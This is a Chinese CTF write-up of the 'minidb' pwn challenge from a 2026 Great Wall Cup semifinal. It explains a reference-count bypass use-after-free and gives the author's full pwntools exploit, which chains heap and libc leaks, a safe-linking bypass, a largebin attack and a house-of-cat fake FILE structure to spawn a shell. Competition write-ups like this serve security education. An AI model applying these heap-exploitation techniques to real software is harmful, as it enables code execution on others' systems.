---
赛事: 第三届「长城杯」网数智安全大赛（防护赛）半决赛
年份: 2026
阶段: 半决赛
题目: minidb
方向: Pwn（键值存储 · 引用计数旁路 UAF · 无 edit 靠堆叠 · house of cat）
来源:
  - 先知社区 hellor《2026 CISCN&长城杯半决赛 AWDP-PWN》2026-04-02
  - https://xz.aliyun.com/news/91900
  - https://github.com/CTF-Archives/2025-CCB-CISCN-Semis（附件 minidb.zip）
抓取时间: 2026-12-13
完整度: 完整（含完整 exp；防御补丁原文未给）
---

# minidb

- 方向：Pwn（AWDP 攻击题）
- 附件：`minidb.zip` → 解出 `pwn`（14472 B）+ `libc.so.6`（2220400 B）
- 附件网盘：<https://pan.quark.cn/s/ed26974c74d5>
- 作者环境：`process('./pwn')`

## 题面

> A minidb system

程序是一个极简键值数据库：

```
>                       # 主提示符
SET <key>               # 设置键（随后 Value> 提示输入值）
GET <key>               # 读取键（输出以 VAL: 开头）
CLONE <src> <dest>      # 复制键
MULTI                   # 开启事务
EXEC                    # 提交事务
ABORT                   # 放弃事务
EXIT                    # 退出
Value>                  # SET 的值输入提示
VAL:                    # GET 的输出前缀
```

## 漏洞点

1. **引用计数旁路**：正常逻辑只在"堆块引用数为 0"时才 `free`，但程序里有**一条分支不看引用数就直接 free** → **UAF**。
2. **free 后不清内容**：`free` 之后堆块数据原样保留 → **信息残留**，可直接 `GET` 读到别人/自己的旧数据（泄 heap、泄 libc）。

## 利用思路

程序**没有 `edit` 功能**，所以不能直接改已 free 的块。作者的解法是：

> 通过预留指针造成堆叠（overlap）来修改已经 free 的堆块，最后走 **house of cat**。

拆解：

- `MULTI` / `EXEC` 事务机制会预分配/预留指针，配合 `CLONE` 让两个 key 指向同一块 → 一个释放、另一个还能写 → 等价于 UAF 下的写原语；
- 先用 `GET` 泄 heap（unsorted bin 残留的 fd/bk），再泄 libc（`_IO_2_1_stdout_` 侧，偏移 `0x21ace0`）；
- safe-linking：伪造指针要 `target ^ ((chunk_addr) >> 12)`，作者的 `key1 = (heap >> 12) + 1`；
- 最后 largebin attack 改 `_IO_list_all`，伪造 `_IO_FILE_plus` 走 **house of cat**，`_IO_wfile_jumps + 0x30` → `system("/bin/sh")`。

## 完整 exp（作者原文）

```python
#!/usr/bin/python3
from pwn import *

context(log_level="debug", os="linux", arch="amd64")

pr = lambda x: success('\x1b[01;38;5;214m' + hex(x) + '\x1b[0m')
sl = lambda x: p.sendline(x)
s  = lambda x: p.send(x)
rt = lambda x: p.recvuntil(x)
ru = lambda x: u64(p.recv(x).ljust(8, b'\x00'))
ri = lambda x: int(p.recv(x), 16)
it = lambda: p.interactive()

file_name = './pwn'
p = process(file_name)
elf  = ELF(file_name)
libc = elf.libc

pie = 1
def dbg(*addrs):
    pay = ''
    if pie:
        for i in addrs:
            pay += 'b *$rebase( ' + str(i) + ')' + '\n'
    else:
        for i in addrs:
            pay += 'b *' + str(i) + '\n'
    gdb.attach(p, pay)


def set_content(key, value):
    rt("> ")
    sl(b"SET " + key)
    rt("Value> ")
    sl(value)


def get_content(key):
    rt("> ")
    sl(b"GET " + key)
    rt("VAL: ")


def clone(src_key, dest_key):
    rt("> ")
    sl(b"CLONE " + src_key + b' ' + dest_key)


def multi():
    rt("> ")
    sl(b"MULTI")


def exec_():
    rt("> ")
    sl(b"EXEC")


def abort():
    rt("> ")
    sl(b'ABORT')


# ============ 第一阶段：泄 heap ============
multi()
set_content(b'a', b'a' * 0x4f0)
set_content(b'a', b'a' * 0x500)      # 同 key 扩容
multi()
set_content(b'b', b'a' * 0x500)
clone(b'b', b'c')
set_content(b'b', b'a' * 0x500)
set_content(b'd', b'a' * 0x510)
get_content(b'c')                    # 残留泄 heap
heap = ru(6)
pr(heap)
exec_()
set_content(b'a', b'a' * 0x510)

# ============ 第二阶段：泄 libc ============
set_content(b'e', b'a' * 0x960)
get_content(b'c')
libc.address = ru(6) - 0x21ace0
pr(libc.address)

# ============ 第三阶段：堆叠 + safe-linking 绕过 ============
key1 = (heap >> 12) + 1
set_content(p8(110), b'a' * 0x500)
multi()
set_content(p8(111), b'a' * 0x500)
clone(p8(111), p64(key1))            # 把伪造指针链进 bin
clone(p8(111), p8(113))
set_content(p8(111), b'a' * 0x100)
exec_()
set_content(p8(110), b'a' * 0x100)
set_content(p8(114), b'a' * 0x500 + flat(0, 0x51, 0, 0))
multi()
set_content(p8(115), b'a' * 0x30)
exec_()
set_content(p8(115), b'a' * 0x100)
multi()
set_content(p64(key1), b'a' * 100)
exec_()
set_content(p8(114), b'a' * 0x100)

# largebin attack 目标：_IO_list_all
target = ((heap + 0x19d0) >> 12) ^ (libc.sym["_IO_list_all"] - 0x10)
set_content(p8(115), b'a' * 0x500 + flat(0, 0x51, target, 0))

# ============ 第四阶段：伪造 _IO_FILE_plus，house of cat ============
fake_addr = heap + 0x1c40            # 伪造的 _IO_list_all 指向的堆数据区

pay = flat({
    0x0:  b"/bin/sh\0",                          # _flags = rdi
    0x8:  p64(1),                                # wide->data->write_base 与 mode
    0x10: p64(0xdeadbeef),                       # wide->data->write_ptr 与 rdx
    0x18: p64(libc.sym["system"]),                # call
    0x88: p64(fake_addr + 0x30),                 # _lock：可写且 == 0
    0xa0: p64(fake_addr - 0x10),                 # wide_data
    0xc0: p64(1),                                # mode
    0xd0: p64(fake_addr),                        # rax
    0xd8: p64(libc.sym["_IO_wfile_jumps"] + 0x30),
}, filler=b'\0')

set_content(p8(117), pay)
set_content(p8(114), b'a' * 0x30)
set_content(p8(110), flat(fake_addr) + b'a' * 0x28)

rt("> ")
sl("EXIT")        # 触发 flush → house of cat → system("/bin/sh")
it()
```

关键偏移与常量：

| 项 | 值 |
|---|---|
| libc 泄露偏移 | `0x21ace0` |
| safe-linking 反掩码 | `key1 = (heap >> 12) + 1` |
| largebin 目标 | `((heap+0x19d0)>>12) ^ (_IO_list_all-0x10)` |
| 伪造结构位置 | `heap + 0x1c40` |
| house of cat 跳板 | `_IO_wfile_jumps + 0x30` |
| 触发点 | `EXIT`（进程退出时 `_IO_flush_all`） |

## 防御（AWDP 防守分）

**作者文中未给出本题补丁**（只说了防御要求：**补丁 ≤ 5 字节且长度必须一致**）。

按题意保守做法（等长改动）：

- 那条"不看引用计数就 free"的分支，把无条件跳转改成跳过 → 例如把 `jmp` / 分支条件取反，仍是 2~5 字节；
- 或在 `free` 后补一句清指针 —— 但受 5 字节上限约束，通常只能挑最短的那条改。

> 本整理不臆造具体字节，若需精确补丁请以官方附件二进制为准自行定位。

## 要点

- "没有 edit"不等于没写原语：`CLONE` + 事务预留指针可以做堆叠，堆叠就能改已 free 的块。
- 这里同时用到了 **safe-linking**（`>>12`）和 **house of cat**——说明本题 libc 版本较新（≥ 2.31 系），和同场 catchme 的 2.27 形成对比。
- 泄地址全靠"free 后不清内容"的残留，所以第一阶段必须先把 unsorted bin 做出来。

## 参考

- 先知社区 hellor《2026 CISCN&长城杯半决赛 AWDP-PWN》<https://xz.aliyun.com/news/91900>
- 附件网盘 <https://pan.quark.cn/s/ed26974c74d5>
- 原仓库 <https://github.com/CTF-Archives/2025-CCB-CISCN-Semis>
